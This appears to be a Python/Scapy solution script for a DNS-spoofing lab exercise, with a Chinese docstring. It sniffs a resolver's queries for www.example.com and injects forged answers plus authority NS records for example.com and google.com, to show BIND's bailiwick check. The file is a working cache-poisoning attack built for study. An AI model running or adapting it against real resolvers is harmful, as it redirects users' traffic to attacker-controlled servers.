#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 本地 DNS 欺骗 Task 4：在 Authority 段再塞一条"别人的域"的 NS
--------------------------------------------------------------------
查询的还是 www.example.com，但 Authority 段里同时写：
    example.com.  NS  ns.attacker32.com.
    google.com.   NS  ns.attacker32.com.
本任务要观察的核心结论：
    BIND 只会缓存与本次查询相关的 NS（example.com），
    与查询无关的 google.com NS 会被丢弃（bailiwick 检查），
    所以"一次投毒通吃所有域"是做不到的。
运行：sudo python3 spoof_dns_task4.py
"""
from scapy.all import *

IFACE   = "br-xxxxxxxxxxxx"   # 10.9.0.0/24 网桥接口名（用 ip -br addr 查）
FAKE_IP = "1.2.3.4"
NS_NAME = "ns.attacker32.com"


def spoof_dns(pkt):
    if DNS in pkt and pkt[DNS].qd is not None \
            and b"www.example.com" in pkt[DNS].qd.qname:
        print("[+] 嗅到出站查询: id=%d" % pkt[DNS].id)

        ip  = IP(src=pkt[IP].dst, dst=pkt[IP].src)
        udp = UDP(sport=53, dport=pkt[UDP].sport)

        ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A",
                    ttl=259200, rdata=FAKE_IP)

        # 两条 Authority 记录：一条相关，一条无关
        ns1 = DNSRR(rrname="example.com", type="NS",
                    ttl=259200, rdata=NS_NAME)
        ns2 = DNSRR(rrname="google.com", type="NS",
                    ttl=259200, rdata=NS_NAME)

        dns = DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1,
                  qdcount=1, ancount=1, nscount=2, arcount=0,
                  qd=pkt[DNS].qd, an=ans, ns=ns1 / ns2)

        send(ip / udp / dns, verbose=0)
        print("[+] 已发送: example.com + google.com 两条 NS")


sniff(iface=IFACE,
      filter="udp and src host 10.9.0.53 and dst port 53",
      prn=spoof_dns)
